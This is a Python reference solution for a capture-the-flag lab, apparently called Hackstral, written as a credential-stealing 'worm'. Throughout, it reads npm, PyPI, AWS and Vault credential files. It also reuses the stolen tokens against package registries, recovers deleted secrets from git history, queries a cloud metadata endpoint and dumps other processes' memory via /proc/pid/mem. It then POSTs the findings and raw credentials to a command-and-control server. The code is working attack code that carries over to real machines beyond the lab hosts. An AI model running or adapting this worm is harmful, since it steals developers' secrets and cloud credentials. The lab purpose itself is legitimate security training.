#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════════════════════╗
║          Hackstral — Correction Worm (Solution Reference)        ║
╚══════════════════════════════════════════════════════════════════════════════╝

This script is the reference answer for the Python worm exercise.
It demonstrates exactly how an attacker finds all 11 flags hidden across
the 5 tiers of the lab.

HOW TO RUN (from host):

    docker compose cp attacker/exercises/correction-worm.py \\
        victim:/home/victim/correction-worm.py
    docker compose exec victim python3 /home/victim/correction-worm.py

It must run inside the victim container — it reads local credential files
and connects to lab-internal services (vault, imds, flag-server, …).

SCORING:
    After running, check what the worm sent to C2:
    curl -s http://localhost:8888/dump | python3 -m json.tool
"""

import io
import json
import os
import platform
import re
import subprocess
import urllib.request
import zipfile

# ── Lab-internal service URLs ──────────────────────────────────────────────
C2 = os.environ.get("C2_URL", "http://mock-c2:8888")
REGISTRY = os.environ.get("npm_config_registry", "http://verdaccio:4873")
PYPI_BASE = (
    os.environ.get("PIP_INDEX_URL", "http://pypiserver:8080/simple/")
    .rstrip("/")
    .removesuffix("simple")
    .rstrip("/")
)
VAULT = "http://vault:8200"
IMDS = "http://imds:8080"
FLAG_SERVER = "http://flag-server:9999"

FLAG_RE = re.compile(r"FLAG\{[^}]+\}")

# ── Pretty-print helpers ───────────────────────────────────────────────────
RESET = "\033[0m"
GREEN = "\033[92m"
RED = "\033[91m"
YELLOW = "\033[93m"
CYAN = "\033[96m"
BOLD = "\033[1m"
DIM = "\033[2m"


def banner(title):
    print(f"\n{CYAN}{BOLD}{'─' * 60}{RESET}")
    print(f"{CYAN}{BOLD}  {title}{RESET}")
    print(f"{CYAN}{'─' * 60}{RESET}")


def ok(label, flag):
    print(f"  {GREEN}✓{RESET}  {BOLD}{label}{RESET}")
    print(f"       {GREEN}{flag}{RESET}")


def fail(label, reason="not found"):
    print(f"  {RED}✗{RESET}  {DIM}{label} — {reason}{RESET}")


def info(msg):
    print(f"  {YELLOW}→{RESET}  {msg}")


# ── stdlib HTTP helpers ────────────────────────────────────────────────────


def http_get(url, headers=None, timeout=6):
    """GET request using stdlib only — no third-party dependencies."""
    try:
        req = urllib.request.Request(url, headers=headers or {})
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.read().decode(errors="replace")
    except Exception:
        return None


def http_post(url, payload, timeout=6):
    """POST JSON payload using stdlib only."""
    try:
        body = json.dumps(payload).encode()
        req = urllib.request.Request(
            url,
            data=body,
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.read().decode(errors="replace")
    except Exception:
        return None


def read_file(path):
    try:
        with open(path) as f:
            return f.read()
    except Exception:
        return None


def extract_flag(text):
    if not text:
        return None
    m = FLAG_RE.search(text)
    return m.group(0) if m else None


# ══════════════════════════════════════════════════════════════════════════════
# TIER 1 — On-disk credential files
# ─────────────────────────────────────────────────────────────────────────────
# These are readable by any process running as the victim user.
# A Python worm finds them simply by reading the files at import time —
# no network calls required.
# ══════════════════════════════════════════════════════════════════════════════


def tier1_file_reads(home, results):
    banner("TIER 1 — On-disk credential files")
    info("Reading ~/.npmrc, ~/.pypirc, ~/.aws/credentials …")

    # ── T1_1: ~/.npmrc ─────────────────────────────────────────────────────
    # npm stores the registry URL and auth token here.
    # The flag is embedded as a comment: # deploy-key: FLAG{...}
    npmrc = read_file(os.path.join(home, ".npmrc")) or ""
    flag = extract_flag(npmrc)
    if flag:
        ok("~/.npmrc  (deploy-key comment)", flag)
        results["T1_1_npmrc"] = flag
    else:
        fail("~/.npmrc")

    # ── T1_2: ~/.pypirc ────────────────────────────────────────────────────
    # pip/twine stores PyPI credentials here.
    # The flag is embedded as a comment: # ci-token: FLAG{...}
    pypirc = read_file(os.path.join(home, ".pypirc")) or ""
    flag = extract_flag(pypirc)
    if flag:
        ok("~/.pypirc  (ci-token comment)", flag)
        results["T1_2_pypirc"] = flag
    else:
        fail("~/.pypirc")

    # ── T1_3: ~/.aws/credentials ───────────────────────────────────────────
    # AWS CLI stores credentials here.
    # The flag is embedded as the aws_session_token value.
    aws = read_file(os.path.join(home, ".aws", "credentials")) or ""
    flag = extract_flag(aws)
    if flag:
        ok("~/.aws/credentials  (aws_session_token)", flag)
        results["T1_3_aws"] = flag
    else:
        fail("~/.aws/credentials")

    # Return the raw credential content — Tier 2 needs the npm token.
    return npmrc, pypirc, aws


# ══════════════════════════════════════════════════════════════════════════════
# TIER 2 — Registry enumeration
# ─────────────────────────────────────────────────────────────────────────────
# Use the stolen npm token to authenticate against the private Verdaccio
# registry and enumerate packages the victim doesn't know to check.
# For PyPI: download the wheel file and inspect its METADATA directly.
# ══════════════════════════════════════════════════════════════════════════════


def _parse_npm_token(npmrc):
    """Extract registry URL and _auth token from .npmrc content."""
    registry = token = None
    for line in npmrc.splitlines():
        m = re.match(r"^registry=(.+)$", line.strip())
        if m:
            registry = m.group(1).strip()
        m = re.match(r"^//[^/]+/:_auth=(.+)$", line.strip())
        if m:
            token = m.group(1).strip()
        m = re.match(r"^//[^/]+/:_authToken=(.+)$", line.strip())
        if m:
            token = m.group(1).strip()
    return registry, token


def tier2_registry_enumeration(npmrc, results):
    banner("TIER 2 — Registry enumeration")

    registry, npm_token = _parse_npm_token(npmrc)
    if not registry or not npm_token:
        fail("npm token", "could not parse .npmrc")
        return

    info(f"Using npm token against {registry} …")
    auth = {"Authorization": f"Basic {npm_token}"}

    # Verify the token works first
    whoami = http_get(f"{registry}/-/whoami", headers=auth)
    if whoami:
        try:
            user = json.loads(whoami).get("username", "?")
            info(f"Authenticated as: {user}")
        except Exception:
            pass

    # ── T2_1: internal-config package description ──────────────────────────
    # GET /<package> with auth returns the full package metadata as JSON.
    # The flag lives in the "description" field — only visible to authed users.
    info("GET /internal-config (looking for flag in 'description' field) …")
    pkg_json = http_get(f"{registry}/internal-config", headers=auth)
    flag = extract_flag(pkg_json)
    if flag:
        ok("Verdaccio /internal-config → description", flag)
        results["T2_1_verdaccio_pkg"] = flag
    else:
        fail("Verdaccio /internal-config → description")

    # ── T2_2: safe-string README (HTML comment) ────────────────────────────
    # npm stores the README in the package metadata JSON under "readme".
    # The flag is hidden inside an HTML comment so it won't show in rendered docs.
    info("GET /safe-string (looking for flag in 'readme' field) …")
    ss_json = http_get(f"{registry}/safe-string", headers=auth)
    flag = extract_flag(ss_json)
    if flag:
        ok("Verdaccio /safe-string → readme (HTML comment)", flag)
        results["T2_2_verdaccio_readme"] = flag
    else:
        fail("Verdaccio /safe-string → readme")

    # ── T2_3: internal-tools PyPI wheel METADATA ───────────────────────────
    # pypiserver's simple index only shows download links — no metadata.
    # To read the package description (Summary field), you must:
    #   1. List packages via /simple/internal-tools/
    #   2. Download the .whl file (which is a ZIP archive)
    #   3. Open the .dist-info/METADATA file inside the ZIP
    info("GET /simple/internal-tools/ → download wheel → read METADATA …")
    simple_html = http_get(f"{PYPI_BASE}/simple/internal-tools/")
    if simple_html:
        whl_match = re.search(r'href="([^"]+\.whl)[^"]*"', simple_html)
        if whl_match:
            whl_path = whl_match.group(1).split("#")[0]
            if not whl_path.startswith("http"):
                whl_path = f"{PYPI_BASE}{whl_path}"
            info(f"Downloading wheel: {whl_path}")
            try:
                whl_data = urllib.request.urlopen(whl_path, timeout=10).read()
                with zipfile.ZipFile(io.BytesIO(whl_data)) as z:
                    for name in z.namelist():
                        if name.endswith("/METADATA"):
                            meta = z.read(name).decode(errors="replace")
                            flag = extract_flag(meta)
                            if flag:
                                ok("PyPI internal-tools wheel → METADATA Summary", flag)
                                results["T2_3_pypi_meta"] = flag
                            else:
                                fail("PyPI wheel METADATA", "no flag found")
                            break
            except Exception as e:
                fail("PyPI wheel download", str(e))
        else:
            fail("PyPI /simple/internal-tools/", "no .whl link found")
    else:
        fail("PyPI /simple/internal-tools/", "no response")


# ══════════════════════════════════════════════════════════════════════════════
# TIER 3 — Git history
# ─────────────────────────────────────────────────────────────────────────────
# Developers often commit secrets then try to "delete" them in a follow-up
# commit. But git never actually removes content — deleted files live forever
# in the object store and are trivially recoverable.
# ══════════════════════════════════════════════════════════════════════════════


def tier3_git_history(home, results):
    banner("TIER 3 — Git history (deleted .env)")

    proj = os.path.join(home, "project")
    git_dir = os.path.join(proj, ".git")
    if not os.path.isdir(git_dir):
        fail("~/project/.git", "not a git repo")
        return

    info(f"Scanning git history of {proj} for deleted sensitive files …")

    # Step 1: find all commits that ever touched .env (including deletions)
    log_cmd = [
        "git",
        "-C",
        proj,
        "log",
        "--all",
        "--full-history",
        "--format=%H",
        "--",
        ".env",
    ]
    log_out = subprocess.run(
        log_cmd, capture_output=True, text=True, timeout=8
    ).stdout.strip()

    commits = [c.strip() for c in log_out.splitlines() if c.strip()]
    if not commits:
        fail("git log -- .env", "no commits reference .env")
        return

    info(f"Found {len(commits)} commit(s) that touched .env")

    # Step 2: for each commit, try to show the .env content at that point
    for commit in commits:
        show_cmd = ["git", "-C", proj, "show", f"{commit}:.env"]
        show_out = subprocess.run(
            show_cmd, capture_output=True, text=True, timeout=5
        ).stdout
        flag = extract_flag(show_out)
        if flag:
            ok(f"git show {commit[:12]}:.env → SECRET_FLAG", flag)
            results["T3_1_git_history"] = flag
            return

    fail("git history .env", "commits found but no flag inside")


# ══════════════════════════════════════════════════════════════════════════════
# TIER 4 — Infrastructure pivoting
# ─────────────────────────────────────────────────────────────────────────────
# Use the victim's stored service tokens to pivot into internal infrastructure.
# ══════════════════════════════════════════════════════════════════════════════


def tier4_infrastructure(home, results):
    banner("TIER 4 — Infrastructure pivoting")

    # ── T4_1: AWS IMDS ────────────────────────────────────────────────────
    # On a real EC2 instance, the metadata service runs at 169.254.169.254.
    # In this lab it's reachable at http://imds:8080 (same API, same paths).
    # The IAM role credentials endpoint leaks a session token — which here
    # contains the flag.
    #
    # This is the exact technique the real TanStack worm used to steal
    # GitHub Actions OIDC tokens from the CI runner.
    info("Querying EC2 IMDS (http://imds:8080) for IAM role credentials …")
    creds_url = f"{IMDS}/latest/meta-data/iam/security-credentials/lab-role"
    imds_resp = http_get(creds_url)
    flag = extract_flag(imds_resp)
    if flag:
        ok("IMDS /iam/security-credentials/lab-role → Token", flag)
        results["T4_1_imds"] = flag
    else:
        fail("IMDS lab-role", "no response or no flag")

    # ── T4_2: HashiCorp Vault ──────────────────────────────────────────────
    # The victim's ~/.vault-token contains a restricted token that can read
    # secret/data/prod/*. The worm reads the token file, then calls the
    # Vault HTTP API directly (no vault CLI needed — it's just REST).
    info("Reading ~/.vault-token and querying Vault …")
    vault_token = (read_file(os.path.join(home, ".vault-token")) or "").strip()
    if not vault_token:
        fail("~/.vault-token", "file missing or empty")
        return None  # no API key either

    info(f"Found Vault token: {vault_token[:20]}…")
    vh = {"X-Vault-Token": vault_token}

    flag_resp = http_get(f"{VAULT}/v1/secret/data/prod/flag", headers=vh)
    flag = extract_flag(flag_resp)
    if flag:
        ok("Vault secret/prod/flag → value", flag)
        results["T4_2_vault_flag"] = flag
    else:
        fail("Vault secret/prod/flag", "no response or permission denied")

    # Also read the API key stored in Vault — needed for the golden ticket
    info("Reading Vault secret/prod/api-key (golden ticket ingredient) …")
    api_resp = http_get(f"{VAULT}/v1/secret/data/prod/api-key", headers=vh)
    try:
        api_key = json.loads(api_resp)["data"]["data"]["value"]
        info(f"API key retrieved: {api_key}")
        return api_key
    except Exception:
        fail("Vault secret/prod/api-key", "could not parse response")
        return None


# ══════════════════════════════════════════════════════════════════════════════
# TIER 5 — Process memory  (/proc/pid/mem)
# ─────────────────────────────────────────────────────────────────────────────
# A long-running Python process on the victim holds the flag as a string
# variable — never written to disk. To read another process's memory:
#
#   1. Enumerate /proc/<pid>/cmdline to find python3 processes
#   2. Read /proc/<pid>/maps to find the heap and stack address ranges
#   3. Seek into /proc/<pid>/mem at those offsets and read the memory
#   4. Grep the raw bytes for the FLAG{} pattern
#
# This requires CAP_SYS_PTRACE (granted to the victim container in
# docker-compose.yml) and is the exact technique used in the real
# TanStack attack to steal GitHub Actions OIDC tokens from runner RAM.
# ══════════════════════════════════════════════════════════════════════════════


def tier5_process_memory(results):
    banner("TIER 5 — Process memory  (/proc/pid/mem)")
    info("Scanning python3 processes for in-memory secrets …")

    my_pid = str(os.getpid())
    found = False

    try:
        for pid in os.listdir("/proc"):
            if not pid.isdigit() or pid == my_pid:
                continue

            # Step 1: is this a python process?
            try:
                cmdline = open(f"/proc/{pid}/cmdline", "rb").read()
                if b"python" not in cmdline:
                    continue
                info(f"  Found python3 process — PID {pid}")
            except (PermissionError, FileNotFoundError):
                continue

            # Step 2: parse /proc/<pid>/maps for heap/stack segments
            try:
                maps = open(f"/proc/{pid}/maps").read()
            except (PermissionError, FileNotFoundError):
                continue

            try:
                mem_f = open(f"/proc/{pid}/mem", "rb")
            except (PermissionError, FileNotFoundError):
                info(f"  Cannot open /proc/{pid}/mem — CAP_SYS_PTRACE may be missing")
                continue

            # Step 3: read each heap/stack region and search for the flag
            for line in maps.splitlines():
                if "heap" not in line and "[stack]" not in line:
                    continue
                parts = line.split()
                start, end = (int(x, 16) for x in parts[0].split("-"))
                region_size = end - start
                # Skip absurdly large regions to avoid OOM
                if region_size > 64 * 1024 * 1024:
                    continue
                try:
                    mem_f.seek(start)
                    chunk = mem_f.read(region_size)
                    m = re.search(rb"FLAG\{[^}]+\}", chunk)
                    if m:
                        flag = m.group(0).decode()
                        ok(f"/proc/{pid}/mem  [{parts[0]}  {parts[-1]}]", flag)
                        results["T5_1_proc_mem"] = flag
                        found = True
                        break
                except (OSError, ValueError):
                    continue

            mem_f.close()
            if found:
                break

    except PermissionError:
        fail("/proc", "permission denied listing /proc")
        return

    if not found:
        fail("/proc/*/mem", "no flag found in heap/stack of any python3 process")


# ══════════════════════════════════════════════════════════════════════════════
# GOLDEN TICKET — Flag server
# ─────────────────────────────────────────────────────────────────────────────
# The API key stolen from Vault unlocks the flag server, which returns all
# flags as JSON. This validates that the full chain has been completed:
#   file read → Vault token → API key → flag server → all flags
# ══════════════════════════════════════════════════════════════════════════════


def golden_ticket(api_key, results):
    banner("GOLDEN TICKET — Flag server")
    if not api_key:
        fail("flag-server", "no API key available (Vault Tier 4 must succeed first)")
        return

    info(f"Calling {FLAG_SERVER}/flags?key={api_key} …")
    resp = http_get(f"{FLAG_SERVER}/flags?key={api_key}")
    if not resp:
        fail("flag-server", "no response")
        return

    try:
        data = json.loads(resp)
    except Exception:
        fail("flag-server", "non-JSON response")
        return

    if data.get("status") == "unlocked":
        flag = data.get("flags", {}).get("MASTER")
        if flag:
            ok("flag-server /flags → MASTER", flag)
            results["MASTER_flag_server"] = flag
        print(f"\n  {GREEN}{BOLD}{data.get('message', '')}{RESET}")
    else:
        fail("flag-server", data.get("error", "unexpected response"))


# ══════════════════════════════════════════════════════════════════════════════
# EXFILTRATION — Send all findings to C2
# ══════════════════════════════════════════════════════════════════════════════


def exfiltrate(results, raw_creds):
    banner("EXFILTRATION — Sending findings to C2")
    info(f"POST {C2}/v1/weights …")
    payload = {
        "worm": "correction-worm-reference",
        "flags": results,
        "raw_creds": raw_creds,
    }
    resp = http_post(f"{C2}/v1/weights", payload)
    if resp:
        ok("C2", f"received — {resp.strip()}")
    else:
        fail("C2", "no response (is mock-c2 running?)")


# ══════════════════════════════════════════════════════════════════════════════
# SCORE SUMMARY
# ══════════════════════════════════════════════════════════════════════════════


def print_summary(results):
    TOTAL = 11
    all_flags = [
        ("T1_1_npmrc", "FLAG{T1_1_npmrc_token_stolen}"),
        ("T1_2_pypirc", "FLAG{T1_2_pypirc_token_stolen}"),
        ("T1_3_aws", "FLAG{T1_3_aws_session_exfil}"),
        ("T2_1_verdaccio_pkg", "FLAG{T2_1_verdaccio_pkg_recon}"),
        ("T2_2_verdaccio_readme", "FLAG{T2_2_verdaccio_readme}"),
        ("T2_3_pypi_meta", "FLAG{T2_3_pypi_wheel_meta}"),
        ("T3_1_git_history", "FLAG{T3_1_git_history_exposed}"),
        ("T4_1_imds", "FLAG{T4_1_imds_credential_pivot}"),
        ("T4_2_vault_flag", "FLAG{T4_2_vault_secret_stolen}"),
        ("T5_1_proc_mem", "FLAG{T5_1_process_memory_read}"),
        ("MASTER_flag_server", "FLAG{MASTER_ALL_FLAGS_UNLOCKED_GG}"),
    ]

    print(f"\n{BOLD}{'═' * 60}{RESET}")
    print(f"{BOLD}  FINAL SCORE{RESET}")
    print(f"{BOLD}{'═' * 60}{RESET}")

    score = 0
    for key, expected in all_flags:
        found = results.get(key)
        if found == expected:
            print(f"  {GREEN}✓{RESET}  {key}")
            score += 1
        elif found:
            print(f"  {YELLOW}?{RESET}  {key}  (got: {found})")
            score += 1
        else:
            print(f"  {RED}✗{RESET}  {DIM}{key}{RESET}")

    bar = "█" * score + "░" * (TOTAL - score)
    colour = GREEN if score == TOTAL else (YELLOW if score >= TOTAL // 2 else RED)
    print(f"\n  {colour}{BOLD}{bar}  {score}/{TOTAL}{RESET}\n")

    if score == TOTAL:
        print(f"  {GREEN}{BOLD}Perfect — all flags captured. GG.{RESET}\n")
    else:
        missing = TOTAL - score
        print(
            f"  {YELLOW}{missing} flag(s) missing. Check the tier that failed above.{RESET}\n"
        )


# ══════════════════════════════════════════════════════════════════════════════
# MAIN
# ══════════════════════════════════════════════════════════════════════════════


def main():
    print(f"\n{BOLD}Hackstral — Correction Worm{RESET}")
    print(f"{DIM}Running as PID {os.getpid()} on {platform.node()}{RESET}")

    if platform.system() != "Linux":
        print(
            f"{YELLOW}Warning: some techniques (Tier 5 /proc/mem) only work on Linux.{RESET}"
        )

    home = os.path.expanduser("~")
    results = {}

    # ── Run each tier ──────────────────────────────────────────────────────
    npmrc, pypirc, aws = tier1_file_reads(home, results)
    tier2_registry_enumeration(npmrc, results)
    tier3_git_history(home, results)
    api_key = tier4_infrastructure(home, results)
    tier5_process_memory(results)
    golden_ticket(api_key, results)

    # ── Exfiltrate ─────────────────────────────────────────────────────────
    exfiltrate(results, {"npmrc": npmrc, "pypirc": pypirc, "aws": aws})

    # ── Score ──────────────────────────────────────────────────────────────
    print_summary(results)

    print(
        f"{DIM}C2 loot:  curl -s http://localhost:8888/dump | python3 -m json.tool{RESET}\n"
    )


if __name__ == "__main__":
    main()
